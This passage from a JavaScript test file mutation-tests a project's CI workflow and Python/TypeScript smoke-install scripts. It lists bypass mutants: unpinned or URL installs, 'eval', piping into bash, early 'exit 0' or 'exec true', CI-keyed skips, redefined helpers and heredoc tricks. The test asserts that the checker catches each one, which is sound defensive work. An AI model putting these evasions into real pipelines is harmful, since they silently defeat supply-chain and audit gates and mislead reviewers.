  // future jobs without Python installs (npm SBOM, Trivy image SBOM through repo scripts) stay clean (F2, F3)
  const SBOM_JOB = `
  sbom-npm:
    name: gate 11 - npm SBOM (CycloneDX)
    runs-on: ubuntu-24.04
    timeout-minutes: 15
    steps:
      - run: npm ci --ignore-scripts
      - run: npm sbom --sbom-format cyclonedx --omit=dev > sbom-npm.cdx.json
      - run: jq -e '.bomFormat == "CycloneDX" and (.components | length) > 0' sbom-npm.cdx.json
      - name: Trivy image SBOM
        run: |
          bash scripts/install-trivy.sh "$RUNNER_TEMP/bin"
          docker save inguard-sidecar:ci -o "$RUNNER_TEMP/sidecar.tar"
          "$RUNNER_TEMP/bin/trivy" image --input "$RUNNER_TEMP/sidecar.tar" --format cyclonedx --output "$RUNNER_TEMP/sbom-image.cdx.json" --scanners license
`;
  assert.deepEqual(ciProblems(`${text.trimEnd()}\n${SBOM_JOB}`), []);

  // E1 / E2 change a pip-audit line, which is no installer call: gate 6 must catch them on logical lines.
  const AUDIT_SIDE = '          "$RUNNER_TEMP/audit-env/bin/pip-audit" --disable-pip --no-deps --progress-spinner off \\\n            -r docker/requirements-sidecar.lock\n';
  const gate6 = {
    'N7 audit lock inside a multi-line quote': mutate(text, AUDIT_SIDE, `          : '\n${AUDIT_SIDE}          '\n`),
    'N6d audit lock in if false': mutate(text, AUDIT_SIDE, `          if false; then\n${AUDIT_SIDE}          fi\n`),
    'E1 echo continuation before the sidecar -r line': mutate(text, SIDE, '--progress-spinner off \\\n            echo \\\n            -r docker/requirements-sidecar.lock'),
    'E2 the audit line wrapped in a multi-line quote': mutate(text, '          "$RUNNER_TEMP/audit-env/bin/pip-audit" --disable-pip --no-deps --progress-spinner off \\\n            -r docker/requirements-sidecar.lock', "          : '\"$RUNNER_TEMP/audit-env/bin/pip-audit\" --disable-pip --no-deps --progress-spinner off \\\n            -r docker/requirements-sidecar.lock'"),
  };
  for (const [name, mutated] of Object.entries(gate6)) {
    const parsed = YAML.parse(mutated).jobs; // a YAML error must not count as the mutant failing
    assert.throws(() => assertGate6(parsed), /missing whole line|gate 6 step/, `gate 6 must fail: ${name}`);
  }
});

test('AC-1.3 mutants (smoke-install-py.sh, in memory): each makes the check fail', () => {
  const V = '"$venv/bin/python" -m pip install --quiet';
  const INST = `${V} --no-deps --no-index --no-build-isolation "$target"`;
  const BUILDLINE = `  ${V} --require-hashes --only-binary=:all: -r "$BUILD_LOCK"\n`;
  const META = '"$PY" -I "$REPO_ROOT/scripts/check_wheel_metadata.py" "$WHEEL" "$REPO_ROOT/pyproject.toml" || fail "wheel Requires-Dist differs from pyproject.toml"\n';
  const mutants = {
    'former "$target" install': mutate(SMOKE_SH, INST, `${V} --disable-pip-version-check "$target"`),
    'bare pip install foo': mutate(SMOKE_SH, INST, `${V} foo`),
    'lock path that does not exist': mutate(SMOKE_SH, 'ci/locks/core-$PYTAG.lock', 'ci/locks/core-x-$PYTAG.lock'),
    'lock variable unresolved': mutate(SMOKE_SH, '-r "$env_lock"', '-r "$NO_SUCH_LOCK"'),
    'lock variable not a lock': mutate(SMOKE_SH, 'CORE_LOCK="$REPO_ROOT/ci/locks/core-$PYTAG.lock"', 'CORE_LOCK="$REPO_ROOT/pyproject.toml"'),
    'hashes dropped': mutate(SMOKE_SH, `${V} --require-hashes --only-binary=:all: -r "$env_lock"`, `${V} -r "$env_lock"`),
    'build lock removed before the project install': mutate(SMOKE_SH, BUILDLINE, ''),
    'build lock only in a comment': mutate(SMOKE_SH, BUILDLINE, `  # ${BUILDLINE.trim()}\n`),
    'bare install inside the smoke.py heredoc': mutate(SMOKE_SH, 'import importlib\n', 'import importlib\n"$venv/bin/python" -m pip install foo\n'),
    'E15 pip install split across a continuation': mutate(SMOKE_SH, INST, '"$venv/bin/python" -m pip \\\n    install foo'),
    'E12 run_venv target is a URL': mutate(SMOKE_SH, 'run_venv wheel-base "$WHEEL" base', 'run_venv wheel-base "git+https://example.invalid/x.git" base'),
    'E13 literal env-lock argument': mutate(SMOKE_SH, 'run_venv sdist "$SDIST" base "$CORE_LOCK"', 'run_venv sdist "$SDIST" base "$WORK/anything.txt"'),
    'E14 CORE_LOCK reassigned later': mutate(SMOKE_SH, 'run_venv wheel-base', 'CORE_LOCK="$REPO_ROOT/docker/requirements-build.lock"\nrun_venv wheel-base'),
    'E16 metadata check deleted': mutate(SMOKE_SH, META, ''),
    'E16 metadata check only in a comment': mutate(SMOKE_SH, META, `# ${META}`),
    'E17 run_venv wheel-sidecar deleted': mutate(SMOKE_SH, 'run_venv wheel-sidecar "${WHEEL}[sidecar]" sidecar "$SIDECAR_LOCK"\n', ''),
    'E18 run_venv sdist deleted': mutate(SMOKE_SH, 'run_venv sdist "$SDIST" base "$CORE_LOCK"\n', ''),
    'E19 exit 0 after strict mode': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\nexit 0\n'),
    'E20 skipped unless CI': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\n[ -z "${CI:-}" ] || exit 0\n'),
    'smoke run swallowed': mutate(SMOKE_SH, '|| fail "$label smoke failed"', '|| true'),
    'eval in the smoke': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\neval "$X"\n'),
    'S1 venv pip script': mutate(SMOKE_SH, BUILDLINE, `${BUILDLINE}  "$venv/bin/pip" install --quiet foo\n`),
    'S2 fail() redefined': mutate(SMOKE_SH, 'run_venv wheel-base', 'fail() { echo "$*" >&2; }\nrun_venv wheel-base'),
    'S3 run_venv() redefined': mutate(SMOKE_SH, 'run_venv wheel-base', 'run_venv() { log "skip $1"; }\nrun_venv wheel-base'),
    'S4 return 0 first in run_venv': mutate(SMOKE_SH, 'local label="$1" target="$2" mode="$3" env_lock="$4"\n', 'local label="$1" target="$2" mode="$3" env_lock="$4"\n  return 0\n'),
    'S5 if false around the calls': mutate(mutate(SMOKE_SH, 'run_venv wheel-base', 'if false; then\nrun_venv wheel-base'), 'run_venv sdist "$SDIST" base "$CORE_LOCK"\n', 'run_venv sdist "$SDIST" base "$CORE_LOCK"\nfi\n'),
    'S6 fake heredoc in a trailing comment hides exit 0': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\n: # <<true\nexit 0\ntrue\n'),
    'S7 exec true': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\nexec true\n'),
    'S8 skip keyed on RUNNER_TEMP': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\n[ -z "${RUNNER_TEMP:-}" ] || exec true\n'),
    'S8b skip keyed on RUNNER_TEMP with return-free exit': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\n[ -z "${RUNNER_TEMP:-}" ] && log skip\n'),
    'S9 REPO_ROOT reassigned': mutate(SMOKE_SH, 'PIP_LOCK="$REPO_ROOT/scripts/requirements-pip.lock"\n', 'REPO_ROOT="$WORK/r"\nPIP_LOCK="$REPO_ROOT/scripts/requirements-pip.lock"\n'),
    'S10 set +o errexit': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\nset +o errexit\n'),
    'S10b set +eu': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\nset +eu\n'),
    'S11 <<$\'EOT\' heredoc hides the build lock': mutate(SMOKE_SH, BUILDLINE, `  cat > /dev/null <<$'EOT'\n${BUILDLINE}EOT\n`),
    'S12 ANSI-C string spans lines': mutate(SMOKE_SH, BUILDLINE, `  : $'\\'\n${BUILDLINE}  \\''\\'\n`),
    'S13 piped into bash': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\necho x | bash\n'),
    'S14 PATH reassigned': mutate(SMOKE_SH, 'set -euo pipefail\n', 'set -euo pipefail\nPATH=/nonexistent\n'),
    'S15 venv --upgrade-deps': mutate(SMOKE_SH, '"$PY" -m venv "$venv"', '"$PY" -m venv --upgrade-deps "$venv"'),
  };
  for (const [name, mutated] of Object.entries(mutants)) {
    assert.ok(smokeProblems(mutated).length > 0, `mutant must fail the check: ${name}`);
  }
  assert.match(smokeProblems(mutants['bare install inside the smoke.py heredoc']).join('\n'), /inside a heredoc/);
  assert.match(smokeProblems(mutants['build lock only in a comment']).join('\n'), /project install before its pip lock, env lock and docker\/requirements-build\.lock/);
  assert.match(smokeProblems(mutants['lock path that does not exist']).join('\n'), /core-x-cp312\.lock/);
  assert.match(smokeProblems(mutants['E15 pip install split across a continuation']).join('\n'), /backslash continuation/);
  assert.match(smokeProblems(mutants['E19 exit 0 after strict mode']).join('\n'), /exit without a non-zero literal status/);
  assert.match(smokeProblems(mutants['E20 skipped unless CI']).join('\n'), /keyed on CI/);
  for (const [k, re] of Object.entries({
    'S2 fail() redefined': /function fail/, 'S3 run_venv() redefined': /function run_venv/, 'S4 return 0 first in run_venv': /function run_venv differs|forbidden command return/,
    'S5 if false around the calls': /inside control flow/, 'S6 fake heredoc in a trailing comment hides exit 0': /exit without a non-zero literal/, 'S7 exec true': /forbidden command exec/,
    'S8 skip keyed on RUNNER_TEMP': /forbidden command exec/, 'S9 REPO_ROOT reassigned': /assignment to a lock/, 'S10 set +o errexit': /set outside the pinned lines/,
    'S10b set +eu': /set outside the pinned lines/, 'S11 <<$\'EOT\' heredoc hides the build lock': /inside a heredoc|project install before/, 'S12 ANSI-C string spans lines': /quote stays open/,
    'S15 venv --upgrade-deps': /python -m venv with an option/, 'S1 venv pip script': /unrecognised installer line/, 'S14 PATH reassigned': /assignment to a lock/,
  })) assert.match(smokeProblems(mutants[k]).join('\n'), re, k);
  assert.match(smokeProblems(mutants['E14 CORE_LOCK reassigned later']).join('\n'), /assignment to a lock/);
});

test('AC-1.3: the CI-only Python smoke stays wired into gate 3 (a mutation that drops the step fails)', () => {
  assertSmokeWired(jobs.python);
  const dropped = YAML.parse(mutate(text, 'run: bash scripts/smoke-install-py.sh', 'run: echo skipped')).jobs.python;
  assert.throws(() => assertSmokeWired(dropped));
  const renamed = YAML.parse(mutate(text, 'PYTHON: ${{ github.workspace }}/.venv/bin/python', 'PYTHON: python3')).jobs.python;
  assert.throws(() => assertSmokeWired(renamed));
});

test('AC-1.2: lock per job (ARCHITECTURE 10.2); the unicode job installs nothing', () => {
  const envLocks = (job) => {
    const resolve = ciResolver(job);
    const out = new Set();
    for (const { text: l, heredoc } of jobLogicalMarked(job)) {
      const m = heredoc ? null : /-m pip install --require-hashes --only-binary=:all: -r (.+)$/.exec(l.replace(/\$\{\{\s*([^}]*?)\s*\}\}/g, '${{$1}}'));
      for (const p of m ? (resolve(m[1]) ?? []) : []) if (p !== PIP_LOCK_PATH && p !== BUILD_LOCK_PATH) out.add(p);
    }
    return [...out].sort();
  };
  const dev312 = ['ci/locks/dev-cp312.lock'];
  const expected = {
    typescript: dev312,
    python: ['ci/locks/dev-cp312.lock', 'ci/locks/dev-cp314.lock'],
    'lint-rules': ['ci/locks/core-cp312.lock'],
    parity: ['ci/locks/dev-cp312.lock', 'ci/locks/dev-cp314.lock'],
    advisories: ['ci/locks/pip-audit.lock', 'docker/requirements-sidecar.lock'],
    container: dev312,
    unicode: [],
    'schemas-assets': [],
    'offline-eval': [],
  };
  for (const [name, locks] of Object.entries(expected)) assert.deepEqual(envLocks(jobs[name]), locks, name);
  for (const name of ['python', 'parity']) {
    const m = jobs[name].strategy.matrix;
    for (const py of m.python.map(String)) {
      const inc = m.include.filter((i) => String(i.python) === py);
      assert.deepEqual(inc.map((i) => i.lock), [`cp${py.replace('.', '')}`], `${name}: lock tag of python ${py}`);
    }
  }
  assert.ok(!jobLogicalMarked(jobs.unicode).some((l) => callsInstaller(l.text)), 'the unicode job installs nothing');
});

test('no invisible / bidi / format characters in files owned by this task', () => {
  const RAW = /[\p{Cf}\p{Zl}\p{Zp}\u180e]/u; // Cf covers soft hyphen, ZW*, bidi controls, BOM, tags
  for (const rel of ['.github/workflows/ci.yml', 'scripts/smoke-install-ts.sh', 'scripts/smoke-install-py.sh', 'scripts/check_wheel_metadata.py', 'python/tests/test_wheel_metadata.py', 'scripts/.AGENTS.md', 'README.md', 'ts/test/ci-workflow.test.mjs', 'ts/test/.AGENTS.md']) {
    const p = path.join(REPO, rel);
    if (!fs.existsSync(p)) continue;
    const m = RAW.exec(fs.readFileSync(p, 'utf8'));
    assert.ok(!m, `${rel} contains U+${m?.[0].codePointAt(0).toString(16)}`);
  }
});

for (const script of ['smoke-install-ts.sh', 'smoke-install-py.sh']) {
  test(`scripts/${script}: strict mode, trap cleanup, isolation, required checks`, () => {
    const p = path.join(REPO, 'scripts', script);
    const s = fs.readFileSync(p, 'utf8');
    assert.match(s, /^#!\/usr\/bin\/env bash/);
    assert.match(s, /^set -euo pipefail$/m);
    assert.match(s, /^trap cleanup EXIT$/m);
    assert.match(s, /mktemp -d/);
    assert.match(s, /REPO_ROOT="\$\(cd "\$\(dirname "\$\{BASH_SOURCE\[0\]\}"\)\/\.\." && pwd -P\)"/);
    assert.match(s, /verify_?[aA]sset_?[pP]ins/);
    assert.match(s, /default-v1\.yaml/);
    assert.ok(fs.statSync(p).mode & 0o111, 'script must be executable');
    const syntax = spawnSync('bash', ['-n', p], { encoding: 'utf8' });
    assert.equal(syntax.status, 0, syntax.stderr);
    if (script.endsWith('ts.sh')) {
      assert.match(s, /npm pack/);
      assert.match(s, /git\+file:\/\//);
      for (const sub of ['core', 'normalize', 'rules', 'secrets', 'fence', 'detectors', 'span', 'output', 'tool_policy', 'eval-kit']) {
        assert.ok(s.includes(`import * as`) && (s.includes(`inguard/${sub}'`) || s.includes(`/${sub}'`)), `subpath ${sub}`);
      }
      assert.match(s, /\.map/);
      assert.match(s, /inguard\/package\.json/);
      assert.match(s, /smoke\.mjs/);
      assert.match(s, /smoke\.cjs/);
      assert.match(s, /INGUARD_SMOKE_SKIP_GIT/);
      assert.ok(!/\bCI\b/.test(s.replace(/#.*$/gm, '')), 'skip decisions must not key on CI');
      assert.match(s, /TAR_LISTING="\$\(tar -tzf/);
    } else {
      assert.match(s, /-m build --no-isolation --wheel --sdist --outdir "\$DIST"/);
      assert.match(s, /_bundled/);
      assert.match(s, /python" -I /);
      assert.match(s, /\.venv\/bin\/python/);
      assert.ok(!/--outdir\s+"?\$REPO_ROOT\/dist/.test(s));
    }
  });
}
